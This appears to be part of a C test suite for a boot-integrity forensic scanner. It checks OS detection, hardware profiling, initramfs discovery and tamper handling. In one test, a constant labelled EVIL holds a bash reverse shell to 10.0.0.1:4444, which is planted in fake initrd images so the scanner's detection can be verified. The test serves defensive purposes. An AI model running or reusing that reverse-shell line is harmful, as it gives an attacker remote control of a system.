    TEST_PASS("test_btrfs_subvol_root_descent");
}

static void put(const char *rel, const void *data, size_t len) {
    char p[512];
    snprintf(p, sizeof(p), "%s/%s", g_root, rel);
    FILE *fp = fopen(p, "wb");
    if (!fp) return;
    fwrite(data, 1, len, fp);
    fclose(fp);
}

static void puts_file(const char *rel, const char *text) { put(rel, text, strlen(text)); }

static void test_target_os_linux(void) {
    TEST_START("test_target_os_linux");
    static const char *const dirs[] = { "lx", "lx/etc", "lx/usr", "lx/usr/lib", "lx/lib", "lx/lib/modules",
                                        "lx/lib/modules/6.8.0-49-generic", "lx/lib/modules/6.10.0-1",
                                        "lx/lib/modules/6.9.0", "lx/lib/modules/.cache" };
    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) mk(dirs[i]);
    // Absolute symlink: must resolve inside the target, never to the live system's /etc/os-release.
    char link[512], root[512];
    snprintf(link, sizeof(link), "%s/lx/etc/os-release", g_root);
    ASSERT_TRUE(symlink("/etc/os-release", link) == 0, "symlink");
    puts_file("lx/usr/lib/os-release", "NAME=\"Ubuntu\"\nVERSION_ID=\"24.04\"\nPRETTY_NAME=\"Ubuntu 24.04.1 LTS\x1b[2J\"\n");
    snprintf(root, sizeof(root), "%s/lx", g_root);
    char os[128], ver[64], build[64];
    forensic_detect_target_os(root, false, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_STR_EQ(os, "Ubuntu 24.04.1 LTS?[2J", "PRETTY_NAME from /usr/lib/os-release, escape byte neutralised");
    ASSERT_STR_EQ(ver, "24.04", "VERSION_ID without quotes");
    ASSERT_STR_EQ(build, "kernel 6.10.0-1", "Newest kernel in natural version order");

    puts_file("lx/usr/lib/os-release", "NAME='Debian GNU/Linux'\n");
    forensic_detect_target_os(root, false, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_STR_EQ(os, "Debian GNU/Linux", "NAME when PRETTY_NAME is absent");
    ASSERT_STR_EQ(ver, "", "No VERSION_ID");
    TEST_PASS("test_target_os_linux");
}

static uint8_t g_hive[0x3000];

static size_t version_hive(const char *product, const char *display, const char *release, const char *build, bool ubr) {
    hv_t h;
    hv_init(&h, g_hive, sizeof(g_hive));
    uint32_t v[5], n = 0;
    v[n++] = hv_string(&h, "ProductName", product);
    v[n++] = hv_string(&h, display ? "DisplayVersion" : "ReleaseId", display ? display : release);
    v[n++] = hv_string(&h, "CurrentBuild", build);
    if (ubr) v[n++] = hv_dword(&h, "UBR", 4602);
    uint32_t cv = hv_key(&h, "CurrentVersion", NULL, 0, v, n);
    uint32_t nt = hv_key(&h, "Windows NT", &cv, 1, NULL, 0);
    uint32_t ms = hv_key(&h, "Microsoft", &nt, 1, NULL, 0);
    return hv_root(&h, hv_key(&h, "ROOT", &ms, 1, NULL, 0));
}

static void test_target_os_windows(void) {
    TEST_START("test_target_os_windows");
    static const char *const dirs[] = { "win", "win/WINDOWS", "win/WINDOWS/system32", "win/WINDOWS/system32/config" };
    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) mk(dirs[i]);
    char root[512], os[128], ver[64], build[64];
    snprintf(root, sizeof(root), "%s/win", g_root);
    put("win/WINDOWS/system32/config/SOFTWARE", g_hive, version_hive("Windows 10 Pro", "23H2", NULL, "22631", true));
    forensic_detect_target_os(root, true, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_STR_EQ(os, "Windows 11 Pro", "Build 22000 and later is Windows 11 whatever ProductName says");
    ASSERT_STR_EQ(ver, "23H2", "DisplayVersion");
    ASSERT_STR_EQ(build, "22631.4602", "CurrentBuild.UBR");

    // A full scan takes the OS from the SOFTWARE hive winboot already loads; with winboot off it reads it itself.
    put("win/WINDOWS/system32/ntoskrnl.exe", "MZ", 2);
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    bool enabled[SCAN_MOD_COUNT];
    for (int pass = 0; pass < 2; pass++) {
        for (int i = 0; i < SCAN_MOD_COUNT; i++) enabled[i] = pass == 0 || i != SCAN_MOD_WINBOOT;
        memset(r, 0, sizeof(*r));
        ASSERT_INT_EQ(forensic_scan_run(NULL, root, enabled, NULL, NULL, NULL, r), BOOTLE_OK, "Windows scan runs");
        ASSERT_STR_EQ(r->target_os, "Windows 11 Pro", "Scan reports the target OS");
        ASSERT_STR_EQ(r->target_os_build, "22631.4602", "Scan reports the build");
        if (pass == 0) ASSERT_STR_EQ(r->winboot.os_name, "Windows 11 Pro", "winboot read the OS from its SOFTWARE hive");
    }
    ASSERT_STR_EQ(r->winboot.os_name, "", "winboot off: no hive read by it");
    free(r);
    char gone[600];
    snprintf(gone, sizeof(gone), "%s/win/WINDOWS/system32/ntoskrnl.exe", g_root);
    remove(gone);

    put("win/WINDOWS/system32/config/SOFTWARE", g_hive, version_hive("Windows 10 Pro", NULL, "2009", "19045", false));
    forensic_detect_target_os(root, true, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_STR_EQ(os, "Windows 10 Pro", "Windows 10 stays Windows 10");
    ASSERT_STR_EQ(ver, "2009", "ReleaseId fallback");
    ASSERT_STR_EQ(build, "19045", "No UBR");

    put("win/WINDOWS/system32/config/SOFTWARE", "junk", 4);
    forensic_detect_target_os(root, true, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_TRUE(!os[0] && !ver[0] && !build[0], "Corrupt hive: all empty");
    TEST_PASS("test_target_os_windows");
}

static void test_host_profile(void) {
    TEST_START("test_host_profile");
    mk("dmi");
    puts_file("dmi/sys_vendor", "LENOVO\n");
    puts_file("dmi/product_name", "  21CB\x07  ThinkPad \n");
    puts_file("dmi/board_vendor", "IGNORED\n");
    puts_file("dmi/bios_vendor", "LENOVO\n");
    puts_file("dmi/bios_version", "N3AET75W (1.40 )\n");
    puts_file("dmi/bios_date", "08/21/2023\n");
    puts_file("cpuinfo", "processor\t: 0\nmodel name\t: Intel(R) Core(TM) i7-1265U\n\nprocessor\t: 1\n"
                         "model name\t: Intel(R) Core(TM) i7-1265U\n");
    puts_file("meminfo", "MemTotal:       16303468 kB\nMemFree:  1 kB\n");
    char dmi[512], cpu[512], mem[512];
    snprintf(dmi, sizeof(dmi), "%s/dmi", g_root);
    snprintf(cpu, sizeof(cpu), "%s/cpuinfo", g_root);
    snprintf(mem, sizeof(mem), "%s/meminfo", g_root);
    forensic_case_summary_t sum;
    memset(&sum, 0, sizeof(sum));
    snprintf(sum.case_id, sizeof(sum.case_id), "KEEP");
    forensic_collect_host_profile(dmi, cpu, mem, &sum);
    ASSERT_STR_EQ(sum.host_system, "LENOVO 21CB? ThinkPad", "sys_vendor + product_name, trimmed, control byte neutralised");
    ASSERT_STR_EQ(sum.host_cpu, "Intel(R) Core(TM) i7-1265U (2 threads)", "CPU model and threads");
    ASSERT_TRUE(sum.host_ram_mib == 15921, "MemTotal in MiB");
    ASSERT_STR_EQ(sum.host_bios_vendor, "LENOVO", "BIOS vendor");
    ASSERT_STR_EQ(sum.host_bios_version, "N3AET75W (1.40 )", "BIOS version");
    ASSERT_STR_EQ(sum.host_bios_date, "08/21/2023", "BIOS date");
    ASSERT_STR_EQ(sum.case_id, "KEEP", "Other summary fields untouched");

    mk("dmi2");
    puts_file("dmi2/board_vendor", "ASUSTeK COMPUTER INC.\n");
    puts_file("dmi2/board_name", "PRIME B550M-A\n");
    snprintf(dmi, sizeof(dmi), "%s/dmi2", g_root);
    snprintf(cpu, sizeof(cpu), "%s/absent", g_root);
    forensic_collect_host_profile(dmi, cpu, cpu, &sum);
    ASSERT_STR_EQ(sum.host_system, "ASUSTeK COMPUTER INC. PRIME B550M-A", "Board fallback");
    ASSERT_TRUE(!sum.host_cpu[0] && sum.host_ram_mib == 0 && !sum.host_bios_vendor[0], "Absent files: empty / 0");
    TEST_PASS("test_host_profile");
}

static void link_in_root(const char *target, const char *name) {
    char p[512];
    snprintf(p, sizeof(p), "%s/%s", g_root, name);
    ASSERT_INT_EQ(symlink(target, p), 0, "symlink");
}

/* Boot images Bootle cannot reach, or finds only by an unusual name, are never passed over in silence. */
static void test_initramfs_not_passed_over(void) {
    TEST_START("test_initramfs_not_passed_over");
    static const char EVIL[] = "#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    write_initrd("booster-linux.img", EVIL);
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_TRUE(r->initramfs.threats_detected > 0, "booster image audited");
    rm_boot("booster-linux.img");

    mk("boot/0123456789abcdef0123456789abcdef");
    mk("boot/0123456789abcdef0123456789abcdef/6.1.0");
    write_initrd("0123456789abcdef0123456789abcdef/6.1.0/initrd", EVIL);
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_TRUE(r->initramfs.threats_detected > 0, "kernel-install image audited");
    rm_boot("0123456789abcdef0123456789abcdef/6.1.0/initrd");

    mk("boot/initrd-folder");
    link_in_root("missing", "boot/initrd.img.old");
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_INITRAMFS], SCAN_STATUS_NA, "A dangling link and a folder are no images");
    rm_boot("initrd.img.old");

    link_in_root("initrd.img-6.1", "boot/initrd.img-6.1");
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->initramfs.images_skipped, 1, "A link loop is an image not audited");
    rm_boot("initrd.img-6.1");
    free(r);
    TEST_PASS("test_initramfs_not_passed_over");
}

/* EFI files planted in the root's own /boot/efi must not stop the disk's ESP from being read. */
static void test_decoy_esp_directory(void) {
    TEST_START("test_decoy_esp_directory");
    uint8_t pe[0x400], mbr[4096] = {0};
    size_t len = build_pe(pe, sizeof(pe));
    char p[256], img[256];
    snprintf(p, sizeof(p), "%s/boot/efi/EFI/BOOT/BOOTX64.EFI", g_root);
    snprintf(img, sizeof(img), "%s/disk.img", g_root);
    mbr[446 + 4] = 0xEF;
    mbr[510] = 0x55;
    mbr[511] = 0xAA;
    FILE *fp = fopen(p, "wb");
    ASSERT_TRUE(fp && fwrite(pe, 1, len, fp) == len && fclose(fp) == 0, "Write decoy");
    fp = fopen(img, "wb");
    ASSERT_TRUE(fp && fwrite(mbr, 1, sizeof(mbr), fp) == sizeof(mbr) && fclose(fp) == 0, "Write disk with an ESP");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(img, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->uefi.efi_files_scanned, 1, "The folder is still scanned");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_ERROR, "The disk's ESP has no node in an image file: not OK");
    free(r);
    unlink(p);
    unlink(img);
    TEST_PASS("test_decoy_esp_directory");
}

static void test_unresolvable_modules_dir(void) {
    TEST_START("test_unresolvable_modules_dir");
    char root[] = "/tmp/test_bootle_mods_XXXXXX", p[128];
    ASSERT_TRUE(mkdtemp(root) != NULL, "mkdtemp");
    snprintf(p, sizeof(p), "%s/lib", root);
    ASSERT_INT_EQ(mkdir(p, 0755), 0, "lib");
    snprintf(p, sizeof(p), "%s/lib/modules", root);
    ASSERT_INT_EQ(symlink("modules", p), 0, "link loop");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_KERNEL], SCAN_STATUS_ERROR, "Modules nobody could list: not OK");
    free(r);
    unlink(p);
    snprintf(p, sizeof(p), "%s/lib", root);
    rmdir(p);
    rmdir(root);
    TEST_PASS("test_unresolvable_modules_dir");
}

/* A live system that failed its own integrity check never reports an engine as OK. Root only: needs a private /run. */
static void test_tampered_live_system(void) {
    TEST_START("test_tampered_live_system");
    if (geteuid() != 0 || unshare(CLONE_NEWNS) != 0 || mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL) != 0 ||
        mount("t", "/run", "tmpfs", 0, NULL) != 0) {
        printf("    note: needs root, skipped\n");
        TEST_PASS("test_tampered_live_system");
        return;
    }
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_KERNEL], SCAN_STATUS_OK, "Sound live system: OK");
    ASSERT_INT_EQ(system("touch /run/bootle-squashfs.tampered"), 0, "flag file");
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    for (int i = 0; i < SCAN_MOD_COUNT; i++) ASSERT_TRUE(r->status[i] != SCAN_STATUS_OK, "No engine counts as run");
    ASSERT_TRUE(r->verdict != SCAN_VERDICT_CLEAN, "Never CLEAN");
    free(r);
    umount("/run");
    TEST_PASS("test_tampered_live_system");
}

int main(void) {
    printf("\n--- Running Forensic Scan Orchestrator Tests ---\n");
    if (!mkdtemp(g_root)) {
        perror("mkdtemp");
        return 1;
    }
    build_rootfs();
    test_rootfs_dir_scan();
    if (geteuid() != 0) {
        test_mount_failure_never_clean();
        test_unreadable_partition_table();
        test_head_hash_unchanged();
    }
    test_rootfs_esp_symlink_escape();
    test_rootfs_esp_used();
    test_long_root_esp_dev();
    test_all_disabled();
    test_highest_severity();
    test_suspicious_verdict();
    test_finding_list();
    test_invalid_args();
    test_quarantine_export();
    test_initramfs_discovery();
    test_initramfs_symlink_escape();
    test_initramfs_not_passed_over();
    test_decoy_esp_directory();
    test_unresolvable_modules_dir();
    test_btrfs_subvol_root_descent();
    test_target_os_linux();
    test_target_os_windows();
    test_host_profile();
    test_tampered_live_system();
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", g_root);
    if (system(cmd) != 0) fprintf(stderr, "warning: cleanup of %s failed\n", g_root);
    TEST_SUMMARY();
    return 0;
}
